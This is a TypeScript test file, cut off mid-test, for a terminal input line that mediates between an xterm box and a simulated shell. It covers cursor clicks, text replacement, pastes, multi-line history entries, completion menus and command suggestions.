// terminal/input/sessionLine.ts between a real terminal and a small shell: what
// the box shows, and what reaches the shell when the line is changed.

import assert from "node:assert/strict";
import { test, type TestContext } from "node:test";
import { Terminal } from "@xterm/xterm";
import type { PasteSource } from "../../paste";
import type { PromptState } from "../../promptState";
import type { Answer } from "../completion";
import { historyOf } from "../history";
import type { LineEdit } from "../lineText";
import { KNOWS_NOTHING, type ShellKnows } from "../shellKnows";
import type { ShellCan } from "../shellLine";
import { insertText, registerLine, SessionLine, type LineAction } from "../sessionLine";

const PROMPT = "dev:~% ";
const LEFT = "\x1b[D";
const RIGHT = "\x1b[C";
const BACKSPACE = "\x7f";
const TAB = "\t";
const COLS = 40;
/** A shell in vi mode: Escape does something by itself. */
const VI: ShellCan = {
  completes: false,
  tells: false,
  escape: 400,
  escapes: false,
  remembers: false,
  redoes: false,
  redraws: false,
};

/**
 * A line editor as far as the keys go that every shell has. It has no marks:
 * an accent of its own takes a key like any other character. It answers when
 * it is told to, so that a test can be faster than the way to it.
 */
class Shell {
  text: string[] = [];
  caret = 0;
  /** What Up brings back. */
  last = "";
  ran: string[] = [];
  received = "";
  private due = "";
  /** How far in front of its place the cursor is drawn when something stands behind it. */
  astray = 0;

  take(bytes: string): void {
    this.received += bytes;
    this.due += bytes;
  }

  /** Reads what has arrived, and returns what it draws. */
  answer(): string {
    const keys = this.due.match(/\x1b\[200~.*?\x1b\[201~|\x1b\[\d+~|\x1b[[O].|\x1b.|./gsu) ?? [];
    this.due = "";
    let out = "";
    for (const key of keys) out += this.press(key);
    return out + this.draw();
  }

  get line(): string {
    return this.text.join("");
  }

  /** What has arrived leads to another line than it says. */
  becomes(line: string): void {
    this.due = "";
    this.set(line);
  }

  draw(): string {
    const front = this.text.slice(0, this.caret).join("");
    // A cursor behind the last column goes to the next row.
    const turn = column(PROMPT + front) === COLS ? " \r" : "";
    const off = this.astray > 0 && this.caret < this.text.length ? `\x1b[${this.astray}D` : "";
    return `\r${PROMPT}${front}${turn}\x1b7${this.line.slice(front.length)}\x1b[J\x1b8${off}`;
  }

  private press(key: string): string {
    if (key === LEFT || key === "\x1bOD") this.caret = Math.max(0, this.caret - 1);
    else if (key === RIGHT || key === "\x1bOC") this.caret = Math.min(this.text.length, this.caret + 1);
    else if (key === BACKSPACE) {
      if (this.caret > 0) this.text.splice(--this.caret, 1);
    } else if (key === "\x01") this.caret = 0;
    else if (key === "\x1b[A") this.set(this.last);
    else if (key === "\x15") this.set("");
    else if (key === "\x03" || key === "\r") {
      if (key === "\r") this.ran.push(this.line);
      this.set("");
      return "\r\n";
    } else if (key.startsWith("\x1b[200~")) this.put(key.slice(6, -6));
    else if (!/^[\x00-\x1f]/.test(key)) this.put(key);
    return "";
  }

  private set(line: string): void {
    this.text = [...line];
    this.caret = this.text.length;
  }

  private put(text: string): void {
    this.text.splice(this.caret, 0, ...text);
    this.caret += [...text].length;
  }
}

/** The column behind `text`. Characters of two columns do not stand across the edge. */
function column(text: string): number {
  let x = 0;
  for (const ch of text) {
    const width = /\p{M}/u.test(ch) ? 0 : /\p{Script=Han}/u.test(ch) ? 2 : 1;
    x = x + width > COLS ? width : x + width;
  }
  return x;
}

/** Until everything that is due at once has run. */
const tick = (): Promise<void> => new Promise((done) => setTimeout(done));

function answerOf(text: string, shown: string[], total = shown.length): Answer {
  const start = text.lastIndexOf(" ") + 1;
  const candidates = shown.map((name) => ({
    shown: name,
    written: name.replaceAll(" ", "\\ "),
    about: "",
    tag: "",
  }));
  return { total, at: { text, caret: text.length }, start, candidates };
}

const names = ({ candidates }: Answer): string[] => candidates.map(({ shown }) => shown);

class Box {
  readonly shell = new Shell();
  readonly line: SessionLine;
  readonly pasted: { text: string; source: PasteSource }[] = [];
  readonly local: string[] = [];
  gaveUp: boolean[] = [];
  onLocal = (): void => undefined;
  uncovered = false;
  runs = false;
  /** The app may suggest commands. */
  suggests = true;
  /** The shell can be asked what there is to complete. */
  offers = false;
  /** What the shell says it can do. */
  can: ShellCan | null = null;
  /** The last thing that went to the shell was the beginning of another key. */
  escapeHangs = false;
  /** What it was asked to change. */
  readonly edits: number[][] = [];
  /** What of its history the shell was asked for. */
  readonly recalled: (string | null)[] = [];
  editsIn: (start: number, end: number, length: number) => boolean = () => false;
  /** What it was asked: to complete the line, or to take the candidate of this number. */
  readonly asked: ("line" | number)[] = [];
  /** What it had been sent each time before that. */
  readonly before: string[] = [];
  /** Whether a question gets to the shell. */
  reach: () => Promise<boolean> = () => Promise.resolve(true);
  /** The lists that were opened. */
  readonly lists: { names: string[]; row: number }[] = [];
  /** The user says yes to the paste that waits. */
  agree: () => Promise<void> = () => Promise.resolve();
  now = 1000;
  reported = { phase: "prompt", commandEpoch: 0 } as PromptState;

  private constructor(readonly terminal: Terminal) {
    this.line = new SessionLine(
      {
        terminal: () => terminal,
        readLine: () => this.read(),
        reported: () => this.reported,
        runs: () => this.runs,
        send: (bytes) => this.shell.take(bytes),
        offers: () => this.offers,
        complete: (choice) => {
          this.asked.push(choice ?? "line");
          this.before.push(this.shell.received);
          return this.reach();
        },
        can: () => this.can,
        edit: (start, end, length) => {
          this.edits.push([start, end, length]);
          return Promise.resolve(this.editsIn(start, end, length));
        },
        recall: (_, text) => {
          this.recalled.push(text ?? null);
          return Promise.resolve(true);
        },
        escapeHangs: () => this.escapeHangs,
        escapeTaken: () => {
          this.escapeHangs = false;
        },
        choices: (answer, row) => this.lists.push({ names: names(answer), row }),
        paste: (text, source, prepare) => {
          this.pasted.push({ text, source });
          this.agree = async () => {
            await prepare?.();
            this.shell.take(`\x1b[200~${text}\x1b[201~`);
          };
        },
        named: () => undefined,
        suggests: () => this.suggests,
        uncover: (uncovered) => {
          this.uncovered = uncovered;
        },
        runLocal: ({ name }) => {
          this.local.push(name);
          this.onLocal();
        },
        gaveUp: (unsent) => this.gaveUp.push(unsent),
        changed: () => undefined,
      },
      () => this.now,
    );
    terminal.onWriteParsed(() => this.line.wrote());
  }

  /** A shell at its prompt, with `line` typed into it. */
  static async open(t: TestContext, line = ""): Promise<Box> {
    const box = new Box(new Terminal({ cols: COLS, rows: 10, allowProposedApi: true }));
    t.after(() => {
      box.line.dispose();
      box.terminal.dispose();
    });
    await box.write(`done\r\n${PROMPT}`);
    if (line !== "") await box.type(line).answer();
    box.shell.received = "";
    return box;
  }

  write(output: string): Promise<void> {
    return new Promise((done) => this.terminal.write(output, done));
  }

  /** The shell has read what was sent, and the terminal shows what it draws. */
  async answer(): Promise<this> {
    await this.write(this.shell.answer());
    return this;
  }

  /** Until nothing is left to wait for. */
  async settle(): Promise<this> {
    for (let i = 0; i < 12; i += 1) {
      await this.answer();
      this.wait(310);
    }
    return this;
  }

  wait(ms: number): this {
    this.now += ms;
    this.line.refresh();
    return this;
  }

  do(action: LineAction): this {
    this.line.perform(action);
    return this;
  }

  /** Runs what is on the line: Enter, and the marks of a command that came and went. */
  async run(): Promise<this> {
    this.do({ kind: "submit", bytes: "\r" });
    this.reports("prompt", 1);
    await this.answer();
    return this.wait(200);
  }

  /** The shell reports something. */
  reports(phase: PromptState["phase"], ended = 0): void {
    const { commandEpoch } = this.reported;
    this.reported = { ...this.reported, phase, commandEpoch: commandEpoch + ended };
  }

  type(text: string): this {
    for (const ch of text) this.do({ kind: "text", text: ch });
    return this;
  }

  /** A shell that can be asked has `line` at its prompt. */
  static async asking(t: TestContext, line: string): Promise<Box> {
    const box = await Box.open(t, line);
    box.offers = true;
    return box;
  }

  /**
   * The shell reads everything up to the question and answers it: its line is
   * now `text`, with the cursor at the end, and these are the candidates for
   * the last word of it.
   */
  async says(text: string, shown: string[] = [], total = shown.length): Promise<Answer> {
    this.shell.answer();
    this.shell.becomes(text);
    await this.answer();
    const answer = answerOf(text, shown, total);
    this.line.answered(answer);
    await tick();
    return answer;
  }

  key(bytes: string): this {
    return this.do({ kind: "send", bytes });
  }

  put(start: number, end: number, text: string): boolean {
    return this.line.insertText({ start, end }, text, "api");
  }

  /** The box shows this line and this cursor, and the shell has the same. */
  has(text: string, caret: number): void {
    this.shows(text, caret);
    const before = this.shell.text.slice(0, this.shell.caret).join("").length;
    assert.deepEqual([this.shell.line, before], [text, caret]);
  }

  shows(text: string, caret: number): void {
    const { view } = this.line;
    assert.deepEqual([view.text, view.caret], [text, caret]);
  }

  /** What the reader of the block model answers, when it is not what it makes of the row. */
  reads: string | null = null;

  private read(): string | null {
    if (this.reads !== null) return this.reads;
    const buffer = this.terminal.buffer.active;
    const row = buffer.getLine(buffer.baseY + buffer.cursorY)?.translateToString(false) ?? "";
    const before = row.slice(0, buffer.cursorX);
    const text = row.trimEnd();
    return (text.length > before.length ? text : before).replace(/^.*?[%>] /, "");
  }
}

test("a click puts the shell's cursor where it was made, and typing goes on there", async (t) => {
  const box = await Box.open(t, "echo hello");
  assert.equal(box.line.moveTo(5), true);
  // At once, before the shell has answered.
  box.shows("echo hello", 5);
  assert.equal(box.shell.received, LEFT.repeat(5));
  box.type("x").key(BACKSPACE).type("漢");
  box.shows("echo 漢hello", 6);
  (await box.answer()).has("echo 漢hello", 6);
  // To the right again, over the wide character, and to where it is already.
  assert.equal(box.line.moveTo(4), true);
  assert.equal(box.line.moveTo(8), true);
  box.shows("echo 漢hello", 8);
  await box.answer();
  (await box.answer()).has("echo 漢hello", 8);
  box.shell.received = "";
  assert.equal(box.line.moveTo(8), true);
  assert.equal(box.shell.received, "");
});

test("an application that asks for other cursor keys gets those", async (t) => {
  const box = await Box.open(t, "ls");
  await box.write("\x1b[?1h");
  box.line.moveTo(0);
  assert.equal(box.shell.received, "\x1bOD\x1bOD");
  (await box.answer()).has("ls", 0);
});

test("a part of the line gives way to other text, wherever it stands", async (t) => {
  const line = "cp notes.txt old/";
  const edits: LineEdit[] = [
    { start: 0, end: 2, text: "mv" },
    { start: 3, end: 12, text: "" },
    { start: 9, end: 12, text: "é漢" },
    { start: 17, end: 17, text: "x" },
    { start: 0, end: 17, text: "ls" },
  ];
  for (const caret of [0, 5, 17]) {
    for (const { start, end, text } of edits) {
      const box = await Box.open(t, line);
      box.line.moveTo(caret);
      await box.answer();
      box.shell.received = "";
      assert.equal(box.put(start, end, text), true);
      const after = line.slice(0, start) + text + line.slice(end);
      box.shows(after, start + text.length);
      (await box.answer()).has(after, start + text.length);
      const erased = box.shell.received.split(BACKSPACE).length - 1;
      assert.equal(erased, end - start, "nothing else was deleted");
    }
  }
});

test("a change waits until the terminal shows what was typed before it", async (t) => {
  const box = await Box.open(t);
  box.type("echo one two");
  box.shell.received = "";
  assert.equal(box.put(5, 8, "1"), true);
  box.type("!").key(BACKSPACE).type("?");
  // It is shown, and nothing is sent yet: what was typed may have become something else.
  box.shows("echo 1? two", 7);
  assert.equal(box.shell.received, "");
  await box.answer();
  (await box.answer()).has("echo 1? two", 7);
});

test("a change is given up when the line has become another one", async (t) => {
  const box = await Box.open(t);
  box.shell.last = "rm -r old";
  box.type("ls old");
  assert.equal(box.put(0, 2, "cat"), true);
  box.type("!").do({ kind: "submit", bytes: "\r" });
  box.shell.received = "";
  // The shell has made something else of what was typed.
  box.shell.becomes("rm -r old");
  await box.write(box.shell.draw());
  (await box.wait(60).settle()).has("rm -r old!", 10);
  // What was typed is there. Nothing was deleted, and nothing was run.
  assert.deepEqual([box.shell.received, box.shell.ran, box.gaveUp], ["!", [], [true]]);
});

test("while a line of several rows cannot be found, only what the cursor stands on is changed", async (t) => {
  const line = "abcdefgh ".repeat(6).trimEnd();
  const box = await Box.open(t, line);
  // The shell draws it again, and its first row is still to come.
  await box.write(`\x1b[A\r\x1b[J[N] ${line}`);
  box.shows(line, line.length);
  assert.equal(box.put(0, 8, "X"), false);
  assert.equal(box.line.moveTo(3), false);
  assert.equal(box.shell.received, "");
  // The character in front of the cursor is the line's, whatever comes above it.
  assert.equal(box.put(line.length - 1, line.length, "X"), true);
  assert.equal(box.shell.received, `${BACKSPACE}X`);
});

test("the prompt is known from what stood there when the first key was pressed", async (t) => {
  const box = await Box.open(t);
  // The last part of this prompt looks like something typed behind its end.
  box.reads = "~ ";
  await box.write("\r\x1b[J> ~ ");
  // Then the end of the prompt is found, and the key comes before the next look.
  box.reads = "";
  box.line.perform({ kind: "text", text: "c" });
  box.reads = "~ c";
  await box.write("c");
  box.shows("c", 1);
});

test("a change that gets no answer is given up", async (t) => {
  const box = await Box.open(t);
  box.type("ls");
  assert.equal(box.put(0, 1, "m"), true);
  box.wait(2900);
  assert.deepEqual([box.gaveUp, box.shell.received], [[], "ls"]);
  box.wait(200);
  assert.deepEqual([box.gaveUp, box.shell.received], [[false], "ls"]);
});

test("where a key goes less far than a character, it takes as many as are needed", async (t) => {
  // This shell passes the thumb and its colour one after the other.
  const box = await Box.open(t, "a 👍🏽 bc");
  assert.equal(box.line.moveTo(1), true);
  (await box.settle()).has("a 👍🏽 bc", 1);
  assert.equal(box.line.moveTo(8), true);
  (await box.settle()).has("a 👍🏽 bc", 8);
  assert.equal(box.put(2, 6, "x"), true);
  box.shows("a x bc", 3);
  (await box.settle()).has("a x bc", 3);
  assert.deepEqual(box.gaveUp, []);
});

test("a tab takes one key, and the terminal shows blanks", async (t) => {
  // The shell draws what it holds as a character of its own in four columns.
  const box = await Box.open(t, "ab");
  const { shell } = box;
  shell.text = ["a", "    ", "b"];
  shell.caret = 3;
  await box.write(shell.draw());
  box.wait(400);
  box.shows("a    b", 6);
  assert.equal(box.line.moveTo(1), true);
  await box.settle();
  box.shows("a    b", 1);
  assert.deepEqual([shell.caret, shell.received], [1, LEFT.repeat(2)]);
  // Half of it cannot be deleted, so nothing is. The other half is nowhere to type.
  assert.equal(box.put(3, 5, ""), true);
  await box.settle();
  assert.equal(box.put(3, 3, "x"), true);
  await box.settle();
  assert.deepEqual([shell.line, box.gaveUp], ["a    b", [false, false]]);
  assert.equal(shell.received.includes(BACKSPACE), false);
  // A click there ends beside it.
  assert.equal(box.line.moveTo(3), true);
  await box.settle();
  assert.deepEqual([box.line.view.caret === 1 || box.line.view.caret === 5, box.gaveUp.length], [true, 2]);
  // All of it goes with one key.
  assert.equal(box.put(1, 5, "-"), true);
  (await box.settle()).has("a-b", 2);
  // Blanks that were typed look the same, and go one by one.
  const typed = await Box.open(t, "a  b");
  assert.equal(typed.put(2, 3, ""), true);
  (await typed.settle()).has("a b", 2);
});

test("a byte that the shell shows as a number takes one key", async (t) => {
  // Where the shell does not know the characters of a file's name.
  const box = await Box.open(t, "ls z");
  box.shell.text.push("\\303", "\\251", "a");
  box.shell.caret = 7;
  await box.write(box.shell.draw());
  box.wait(400);
  box.shows("ls z\\303\\251a", 13);
  assert.equal(box.put(3, 13, "src"), true);
  box.do({ kind: "submit", bytes: "\r" });
  await box.settle();
  assert.deepEqual([box.shell.ran, box.gaveUp], [["ls src"], []]);
});

test("a blank at the end of a row in front of a wide character is not lost", async (t) => {
  const front = "x".repeat(COLS - PROMPT.length - 1);
  // Typed there, or none was and the terminal leaves the column empty.
  for (const blank of [" ", ""]) {
    const box = await Box.open(t);
    box.type(`${front}${blank}漢字`);
    for (let i = 0; i < 4; i += 1) {
      await box.answer();
      box.wait(1000);
      assert.equal(box.line.view.text, `${front}${blank}漢字`);
    }
    // It can be deleted and typed again, with the cursor behind it.
    assert.equal(box.line.moveTo(front.length + blank.length), true);
    await box.settle();
    assert.equal(box.shell.caret, front.length + blank.length);
    if (blank) box.do({ kind: "send", bytes: BACKSPACE });
    else box.type(" ");
    await box.settle();
    const other = `${front}${blank ? "" : " "}漢字`;
    assert.deepEqual([box.line.view.text, box.shell.line], [other, other]);
    // And what stands behind it is found.
    assert.equal(box.line.insertText({ start: other.length - 1, end: other.length }, "語", "api"), true);
    await box.settle();
    assert.equal(box.shell.line, `${other.slice(0, -1)}語`);
    assert.equal(box.line.view.text, box.shell.line);
  }
});

test("a change in front of such a blank is made where it was asked for", async (t) => {
  // It came up from the history: nothing tells whether the blank is there.
  const box = await Box.open(t);
  const front = "abcdefgh".repeat(4);
  box.shell.last = `${front} 漢字 ls`;
  box.key("\x1b[A");
  await box.settle();
  assert.equal(box.line.insertText({ start: 3, end: 5 }, "XY", "api"), true);
  await box.settle();
  assert.equal(box.shell.line, `abcXYfgh${front.slice(8)} 漢字 ls`);
  assert.deepEqual([box.shell.caret, box.line.view.caret], [5, 5]);
});

test("the ends of the line, with keys that every shell has", async (t) => {
  const goTo = (end: "start" | "end", bytes: string | null): LineAction => ({ kind: "goTo", end, bytes });
  const deleteTo = (end: "start" | "end", bytes: string | null): LineAction => ({ kind: "deleteTo", end, bytes });
  const box = await Box.open(t, "ls -la");
  box.do(goTo("start", "\x1b[H"));
  (await box.answer()).has("ls -la", 0);
  box.do(goTo("end", null));
  (await box.answer()).has("ls -la", 6);
  assert.equal(box.shell.received, LEFT.repeat(6) + RIGHT.repeat(6));
  // At the end, the key may be there to take over a suggestion.
  box.shell.received = "";
  box.do(goTo("end", "\x1b[F"));
  assert.equal(box.shell.received, "\x1b[F");
  box.wait(2100).line.moveTo(2);
  (await box.answer()).has("ls -la", 2);
  box.do(deleteTo("end", null));
  (await box.answer()).has("ls", 2);
  box.type(" -a").line.moveTo(3);
  await box.settle();
  box.do(deleteTo("start", "\x15"));
  (await box.answer()).has("-a", 0);
  // There is nothing in front of the cursor, and zsh would delete what is behind it.
  box.shell.received = "";
  box.do(deleteTo("start", "\x15"));
  assert.equal(box.shell.received, "");
  box.do(goTo("end", null));
  await box.answer();
  box.do(deleteTo("start", "\x15"));
  (await box.answer()).has("", 0);
  assert.equal(box.shell.received.endsWith("\x15"), true);
});

test("no control character is typed, whatever brings the text", async (t) => {
  const stop = registerLine("s", (await Box.open(t)).line);
  stop();
  assert.equal(insertText("s", null, "ls", "api"), false);
  for (let code = 0; code < 0xa0; code += 1) {
    const ch = String.fromCharCode(code);
    const control = code < 0x20 || code >= 0x7f;
    const text = `a${ch}b`;
    const ways: ((box: Box) => void)[] = [
      (box) => insertText("s", null, text, "api"),
      (box) => insertText("s", null, text, "drop"),
      (box) => insertText("s", { start: 1, end: 2 }, text, "api"),
      (box) => box.do({ kind: "text", text }),
    ];
    for (const [i, way] of ways.entries()) {
      if (!control && i > 0) continue;
      const box = await Box.open(t, "ls");
      const off = registerLine("s", box.line);
      way(box);
      off();
      assert.equal(box.shell.received, control ? "" : text, `U+${code.toString(16)} ${i}`);
      // It takes the way of a paste, as it was.
      assert.deepEqual(box.pasted.map((paste) => paste.text), control ? [text] : []);
    }
  }
});

test("what the user pastes takes the way of a paste, control characters or not", async (t) => {
  const box = await Box.open(t, "cat notes.txt");
  assert.equal(box.line.insertText(null, " -n", "shortcut"), true);
  assert.deepEqual([box.pasted, box.shell.received], [[{ text: " -n", source: "shortcut" }], ""]);
  // The same goes for a text that is dragged in: letters may be commands here.
  const other = await Box.open(t, "cat notes.txt");
  assert.equal(other.line.insertText(null, "dd", "drop"), true);
  assert.deepEqual([other.pasted, other.shell.received], [[{ text: "dd", source: "drop" }], ""]);
});

test("the selected text goes when the paste comes, and not before", async (t) => {
  const box = await Box.open(t, "cat notes.txt");
  box.line.insertText({ start: 4, end: 9 }, "a\nb", "shortcut");
  assert.equal(box.shell.received, "");
  box.shows("cat notes.txt", 13);
  await box.agree();
  assert.equal(box.shell.received, `${LEFT.repeat(4)}${BACKSPACE.repeat(5)}\x1b[200~a\nb\x1b[201~`);
  // The line has changed since: the paste goes in where the cursor is.
  const other = await Box.open(t, "cat notes.txt");
  other.line.insertText({ start: 4, end: 9 }, "x", "shortcut");
  other.type("!");
  await other.answer();
  other.shell.received = "";
  await other.agree();
  assert.equal(other.shell.received, "\x1b[200~x\x1b[201~");
});

test("a paste takes its turn behind what waits, and what is typed behind it comes behind it", async (t) => {
  const box = await Box.open(t, "echo hello");
  // The way to the shell is long: the click and the Enter wait for the w.
  box.type("w");
  assert.equal(box.line.moveTo(5), true);
  box.do({ kind: "submit", bytes: "\r" });
  box.line.insertText(null, "ls", "shortcut");
  const pasted = box.agree();
  box.type(" x");
  assert.equal(box.shell.received, "w");
  await box.answer();
  await pasted;
  await new Promise((later) => setTimeout(later, 10));
  await box.settle();
  assert.deepEqual([box.shell.ran, box.shell.line, box.gaveUp], [["echo hellow"], "ls x", []]);
  // What the line will be behind it is not known, so nothing else is asked of it.
  const other = await Box.open(t, "echo hello");
  other.type("w").line.moveTo(5);
  other.line.insertText(null, "ls", "shortcut");
  other.agree().catch(() => undefined);
  assert.equal(other.line.moveTo(0), false);
});

test("a paste that cannot have the place it was meant for does not go in anywhere else", async (t) => {
  const box = await Box.open(t, "echo hello");
  box.type("w");
  box.line.insertText({ start: 0, end: 4 }, "cat", "shortcut");
  const refused = assert.rejects(box.agree());
  box.shell.becomes("another line");
  await box.settle();
  await refused;
  assert.deepEqual([box.shell.line, box.gaveUp], ["another line", [false]]);
  // Nor where the cursor cannot stand.
  const tab = await Box.open(t, "ab");
  tab.shell.text = ["a", "    ", "b"];
  tab.shell.caret = 3;
  await tab.write(tab.shell.draw());
  tab.wait(400);
  tab.line.insertText({ start: 3, end: 3 }, "x", "shortcut");
  const nowhere = assert.rejects(tab.agree());
  await tab.settle();
  await nowhere;
  assert.equal(tab.shell.line, "a    b");
  // Nor does one that waits when Control+C drops the line.
  const other = await Box.open(t, "echo hello");
  other.type("w").line.moveTo(0);
  other.line.insertText(null, "x", "shortcut");
  const dropped = assert.rejects(other.agree());
  other.key("\x03");
  await dropped;
  assert.equal(other.shell.received, "w\x03");
});

test("a paste goes to the place it is given, when nothing is replaced as well", async (t) => {
  const box = await Box.open(t, "echo hello");
  assert.equal(box.line.insertText({ start: 0, end: 0 }, "sudo ", "shortcut"), true);
  await box.agree();
  (await box.answer()).has("sudo echo hello", 5);
});

test("a command of several lines is the shell's to show", async (t) => {
  const box = await Box.open(t);
  // Up brings back a command that has a line break in it.
  box.key("\x1b[A");
  await box.write("echo one\r\necho two");
  assert.equal(box.uncovered, false);
  box.wait(100);
  assert.equal(box.uncovered, false);
  // Not its last line as if that were all of it.
  assert.notEqual(box.line.view.text, "echo two");
  box.wait(60);
  assert.deepEqual([box.uncovered, box.line.view.text], [true, ""]);
  // The cursor goes up to its first line, and that is not all of it either.
  box.key("\x1b[A");
  await box.write(`\x1b[A\x1b[${PROMPT.length + 8}G`);
  box.wait(1000);
  assert.deepEqual([box.uncovered, box.line.view.text], [true, ""]);
  // It is not known, so nothing in it can be changed from here.
  box.shell.received = "";
  assert.equal(box.put(0, 0, "x"), false);
  assert.equal(box.line.moveTo(1), false);
  box.type("y");
  assert.equal(box.shell.received, "y");
  // Down: the line is back, and so is the box.
  box.key("\x1b[B");
  await box.write(`\r\x1b[J${PROMPT}ls`);
  assert.equal(box.uncovered, false);
  box.shows("ls", 2);
});

test("a menu below the line changes nothing, but for letters that may be commands", async (t) => {
  const box = await Box.open(t, "cd ");
  box.key("\t");
  await box.write("\r\nold/  src/\x1b[A\x1b[11G");
  box.wait(1000);
  assert.equal(box.uncovered, false);
  box.shows("cd ", 3);
  // Not even when its drawing has had the cursor below the line for a moment.
  await box.write("\r\nnew/");
  box.wait(100);
  await box.write("\x1b[A\x1b[11G");
  box.wait(1000);
  assert.equal(box.uncovered, false);
  // Escape, and k for the command before: it has a line break in it.
  box.can = VI;
  box.wait(0).key("\x1b").type("k");
  await box.write(`\r\x1b[J${PROMPT}echo a\r\necho b\x1b[A\x1b[8G`);
  box.wait(200);
  assert.equal(box.uncovered, true);
});

test("going through the history at speed, a command of several lines is still not one of one", async (t) => {
  const box = await Box.open(t);
  box.key("\x1b[A");
  await box.write("echo one\r\necho two");
  box.wait(30).key("\x1b[A");
  await box.write(`\x1b[A\x1b[${PROMPT.length + 8}G`);
  box.wait(30);
  assert.notEqual(box.line.view.text, "echo one");
  box.wait(150);
  assert.deepEqual([box.uncovered, box.line.view.text], [true, ""]);
});

test("a command of several lines is none of one, though the cursor is in its first", async (t) => {
  // Up looks for what begins like the line, and leaves the cursor where it is.
  const several = `\r\x1b[J${PROMPT}echo one\r\necho two\x1b[A\x1b[${PROMPT.length + 4}G`;
  const box = await Box.open(t, "ech");
  box.key("\x1b[A");
  box.wait(200);
  assert.equal(box.uncovered, false);
  await box.write(several);
  box.wait(200);
  assert.deepEqual([box.uncovered, box.line.view.text], [true, ""]);
  assert.equal(box.put(0, 3, "x"), false);

  // A search has found it: the box cannot show that either. An arrow ends the
  // search, and the command that was found is the line.
  const other = await Box.open(t);
  other.key("\x12").type("ech");
  await other.write(`${several}\x1b7\r\n\nbck-i-search: ech_\x1b8`);
  other.wait(200);
  assert.deepEqual([other.uncovered, other.line.view.search], [true, null]);
  other.key(RIGHT).key(RIGHT);
  await other.write(several);
  other.wait(200);
  assert.deepEqual([other.uncovered, other.line.view.text], [true, ""]);

  // What a later key brings up below the line is a menu again.
  const later = await Box.open(t, "l");
  later.key("\x1b[A");
  await later.write(`\r${PROMPT}ls `);
  later.key("\t");
  await later.write(`\x1b7\r\nold/  src/\x1b8`);
  later.wait(200).wait(200);
  assert.equal(later.uncovered, false);

  // Through a menu the same keys go without another line coming of it.
  const menu = await Box.open(t, "ls ");
  menu.key("\t");
  await menu.write(`\x1b7\r\nold/  src/\x1b8`);
  menu.key("\x1b[B");
  await menu.write(`\r${PROMPT}ls old/\x1b7\r\n\x1b[7mold/\x1b[m  src/\x1b8`);
  menu.wait(1000);
  assert.equal(menu.uncovered, false);
  menu.shows("ls old/", 7);
});

test("a line that may take more rows tells what stands below it", async (t) => {
  const box = await Box.open(t, "ls");
  const menu = `\x1b7\r\nold/  src/\x1b8`;
  await box.write(menu);
  assert.equal(box.line.view.below, false);
  box.type(" aaaaaaaaaaaaaaaaaaaaaaaa");
  await box.answer();
  assert.equal(box.line.view.below, false);
  await box.write(menu);
  assert.equal(box.line.view.below, true);
});

test("a redraw that takes a moment does not uncover the shell's prompt", async (t) => {
  const box = await Box.open(t, "ls");
  box.key("\x0c");
  await box.write("\r\n");
  box.wait(140);
  assert.equal(box.uncovered, false);
  box.shows("ls", 2);
  await box.write(`\x1b[H\x1b[J${PROMPT}ls`);
  box.wait(200);
  assert.equal(box.uncovered, false);
  box.shows("ls", 2);
});

test("Control+C goes out at once, and nothing that waits comes after it", async (t) => {
  const box = await Box.open(t);
  box.type("echo one");
  box.put(0, 4, "cat");
  box.type("x").key("\x03");
  assert.equal(box.shell.received, "echo one\x03");
  (await box.settle()).has("", 0);
});

test("a slash may begin a command of the app, and the shell has nothing of it until then", async (t) => {
  const box = await Box.open(t);
  box.type("/cl");
  assert.deepEqual([box.line.local, box.line.view.text, box.shell.received], ["/cl", "/cl", ""]);
  // It can be changed like any other line.
  assert.equal(box.put(1, 3, "clear"), true);
  assert.equal(box.line.local, "/clear");
  box.do({ kind: "submit", bytes: "\r" });
  assert.deepEqual([box.local, box.line.local, box.shell.received], [["/clear"], null, ""]);
  box.type("/usr");
  (await box.answer()).has("/usr", 4);
  box.key("\x15").type("/");
  await box.answer();
  box.line.insertText(null, "a\nb", "drop");
  assert.deepEqual([box.line.local, box.pasted.length], [null, 1]);
});

test("while a program has the keyboard there is no line to put text into", async (t) => {
  const box = await Box.open(t, "ls");
  box.runs = true;
  box.line.program(true);
  assert.equal(box.line.insertText(null, "x", "api"), false);
  assert.equal(box.line.insertText(null, "x\n", "api"), false);
  assert.deepEqual([box.shell.received, box.pasted, box.line.view.text], ["", [], ""]);
});

/** A shell at its prompt, and `commands` have been run from the box. */
async function after(t: TestContext, ...commands: string[]): Promise<Box> {
  const box = await Box.open(t);
  for (const command of commands) {
    await box.type(command).answer();
    await box.run();
  }
  box.shell.received = "";
  return box;
}

const END = { kind: "goTo", end: "end", bytes: "\x1b[F" } as const;

test("a command that was run is suggested behind its beginning, and is no part of the line", async (t) => {
  const box = await after(t, "git status", "make test");
  assert.equal(box.line.view.suggestion, "");
  box.type("g");
  assert.equal(box.line.view.suggestion, "", "one character is no beginning");
  box.type("i");
  assert.equal(box.line.view.suggestion, "t status");
  box.shows("gi", 2);
  await box.answer();
  assert.equal(box.line.view.suggestion, "t status");
  assert.equal(box.shell.received, "gi");
  box.type("x");
  assert.equal(box.line.view.suggestion, "", "nothing begins like this");
  box.key(BACKSPACE);
  assert.equal(box.line.view.suggestion, "t status");
  // It is never sent unless it is taken.
  await box.answer();
  await box.run();
  assert.deepEqual(box.shell.ran, ["git status", "make test", "gi"]);
});

test("the keys that go right from the end of the line take the suggestion", async (t) => {
  const keys: LineAction[] = [
    { kind: "send", bytes: RIGHT },
    { kind: "send", bytes: "\x1bOC" },
    { kind: "send", bytes: "\x05" },
    { kind: "send", bytes: "\x06" },
    END,
    { ...END, bytes: null },
  ];
  for (const key of keys) {
    const box = await after(t, "git status");
    await box.type("gi").answer();
    box.do(key);
    box.shows("git status", 10);
    assert.equal(box.shell.received, "git status", JSON.stringify(key));
    assert.equal(box.line.view.suggestion, "");
    await box.settle();
    box.has("git status", 10);
    await box.run();
    assert.deepEqual(box.shell.ran, ["git status", "git status"]);
  }
});

test("a word of the suggestion at a time", async (t) => {
  const box = await after(t, "git commit -m x");
  await box.type("gi").answer();
  const word = () => box.key("\x1bf");
  word();
  box.shows("git", 3);
  assert.equal(box.line.view.suggestion, " commit -m x");
  // Faster than the terminal.
  word();
  word();
  box.shows("git commit -m", 13);
  assert.equal(box.line.view.suggestion, " x");
  await box.settle();
  box.has("git commit -m", 13);
  assert.equal(box.shell.received, "git commit -m");
});

test("every other key leaves the suggestion where it is, and one inside the line is the shell's", async (t) => {
  const box = await after(t, "git status");
  await box.type("git").answer();
  box.key(LEFT);
  assert.equal(box.line.view.suggestion, "");
  box.key(RIGHT);
  await box.answer();
  assert.equal(box.shell.received, `git${LEFT}${RIGHT}`);
  assert.equal(box.line.view.suggestion, " status");
  box.key("\t");
